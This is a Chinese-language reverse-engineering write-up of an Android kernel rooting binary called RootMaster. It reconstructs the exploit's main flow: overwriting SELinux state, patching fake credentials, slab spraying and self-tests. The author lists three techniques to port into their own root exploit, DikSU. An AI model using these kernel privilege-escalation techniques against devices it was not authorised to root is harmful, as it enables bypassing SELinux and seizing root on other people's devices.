# RootMaster `.fast.bin` 逆向还原

> 目标文件：`assets/e98260/engines/6.6.118-android15-8-gf72a02f47f4b-abogki551678766-4k.fast.bin`
> 463,320 字节，AArch64 静态 EXEC，剥符号但段表完整
> 工具：`llvm-objdump-18`

## 一、文件结构

```
.rodata        addr=0x200310  off=0x310   size=0x8720
.text          addr=0x21ba40  off=0x1aa40 size=0x51940
.data.rel.ro   addr=0x26e3a0  off=0x6c3a0 size=0xcc0
.init_array    addr=0x26f060  off=0x6d060 size=0x20
.got           addr=0x26f080  off=0x6d080 size=0x188
.data          addr=0x270220  off=0x70220 size=0xbb4
```

vaddr = file_off + 0x200000

## 二、关键函数定位

| 地址 | 作用 | 判定依据 |
|---|---|---|
| `0x21c760`–`0x21d114` | **fake 主流程**（约 2.4 KB） | 六条关键日志字符串的引用点全落在此区间 |
| `0x21dd90` | `fatal_log(msg)` | 打印后进入 `0x21d10c` 死循环 |
| `0x21ddbc` | `stage_write(target, mode, what, ...)` | 被 fake_cred / selinux / fake_uid 反复调用 |
| `0x21df40` | `read_panic_on_warn()` | 读 `/proc/sys/kernel/panic_on_warn`，失败返回 -1 |
| `0x21d114` | `logf(fmt, ...)` | 普通日志 |
| `0x21d10c` | `park_forever()` | `b 0x21d10c` 自跳 |

## 三、还原出的 fake 主流程

```c
/* 0x21c760 */
void run_fake_stage(void)
{
    /* ---- 1. selinux 清零（注意：这是第一步） ---- */
    /* 0x21c76c: x8 = g_selinux_state; x23 = 0xffffffc08237xxxx 掩码 */
    /* 0x21c770: x2 = x8 + 7 */
    if (stage_write(SELINUX_STATE + slide - 7, 0, "selinux"))   /* 0x21c774 */
        fatal_log("selinux write failed");                       /* 0x21d0d0 */

    /* ---- 2. fake_uid 修补 ---- */
    if (stage_write(fake_A + 8, 0, "fake_uid"))                  /* 0x21c7b8 */
        fatal_log("fake uid fix failed");                        /* 0x21d0e8 */

    /* ---- 3. 读 /proc/self/status 拿 Cap 信息 ---- */
    snprintf(buf, 64, "/proc/%d/status", getpid());              /* 0x21c7c0 */
    f = fopen(buf, "r");                                         /* 0x21c7d8 */
    /* 逐行匹配 "Cap"/"Seccomp" 前缀（movk 拼出 0x3a644955 "d:Cap" 等） */

    /* ---- 4. 唤醒子进程 ---- */
    if (write(go_fd, "A", 1) != 1)                               /* 0x21c8d0 */
        logf("[!] child wake write failed\n");                   /* 0x21c8f0 */

    /* ---- 5. 等子进程回报（10 秒） ---- */
    pollfd pf = { .fd = st_fd, .events = POLLIN };               /* 0x21c910 */
    if (poll(&pf, 1, 10000) > 0) {
        n = read(st_fd, &rep, 32);                               /* 0x21c928 */
        if (n == 32 && rep.magic == 0x50474552 /* "REGP" */) {
            logf("[+] child report uid=%d euid=%d setresuid(0,0,0)=%d "
                 "errno=%d resuid=%d/%d/%d\n", ...);             /* 0x21c974 */
            if (rep.ruid | rep.reuid)
                logf("[!] child did not reach euid 0\n");        /* 0x21c988 */
        } else
            logf("[!] child report missing (n=%zd)\n", n);       /* 0x21c9a8 */
    }
}
```

## 四、最关键的三点差异

### 1. `panic_on_warn` 拿不到地址就放弃

```c
/* 0x21d0dc */
fatal_log("panic_on_warn=1 but address unknown");
```

`read_panic_on_warn()` 返回 `-1` 表示读不到。RootMaster 的处理是：

- 如果 `panic_on_warn == 1` 但**地址未知** → 直接 `fatal_log` + `park_forever`
- **绝不带着不确定的地址去写内核**

我们的实现相反：读不到就按「可能是开的」硬写，结果写到错误位置。

### 2. 失败一律 `park_forever`，不继续

```c
0x21d10c:  b 0x21d10c      /* 死循环 */
```

每一个失败分支（`selinux write failed`、`fake uid fix failed`、
`child task not leaked`、`panic_on_warn=1 but address unknown`）都走
`fatal_log` → `park_forever`。

**不带着脏状态往下跑。** 我们的实现常常 `logf` 一句就继续。

### 3. selinux 清零是**第一步**，不是最后

```c
0x21c774:  stage_write(selinux_state + slide - 7, 0, "selinux")   ← 最先
0x21c7b8:  stage_write(fake_A + 8, 0, "fake_uid")                 ← 其次
```

我之前根据 TimerRoot（OPPO 机型）的注释把 selinux 挪到最后，方向反了。

## 五、其他发现

### `slab_own != 31` 是硬性检查

```
[-] plant%d slab_own=%d != 31 (lost records); retryable
```

我们算的 `0x2000 / 0x108 = 31` 是对的。

### 有 SELFTEST 机制

```
[+] plant%d SELFTEST target=A_alias=%#llx (was %#llx)
[+] plant%d padding dropped, releasing the burst
[+] plant%d slab padding=%d
```

它在 plant 之后**自检写入是否真的生效**，再决定是否继续。我们没有这一步。

### MTE 处理

```
Failed to create MTE downgrade timer: %m
Failed to arm MTE downgrade timer: %m
```

处理了 ARM MTE（内存标记扩展）。

## 六、对 DikSU 的可移植结论

**不需要用它的二进制**，但有三条做法值得直接移植：

1. **`panic_on_warn` 未知就放弃** —— 加一个 `if (pow == 1 && !addr) park()`
2. **失败不继续** —— 所有 `logf("... failed")` 之后改成 `park_forever()`
3. **selinux 放第一步** —— 恢复原始顺序

第 3 条与我之前的改动冲突。原始 YuKongA 版本就是 selinux 在前，
我按 OPPO 机型的注释改了顺序，可能是错的。

## 七、复现命令

```bash
# 反汇编整个 fake 主流程
llvm-objdump-18 -d --no-show-raw-insn \
  --start-address=0x21c760 --stop-address=0x21d114 \
  6.6.118-android15-8-gf72a02f47f4b-abogki551678766-4k.fast.bin

# 提取字符串
strings -n 6 *.bin | grep -E "^\[|failed|unknown"

# 字符串 vaddr = file_off + 0x200000
```
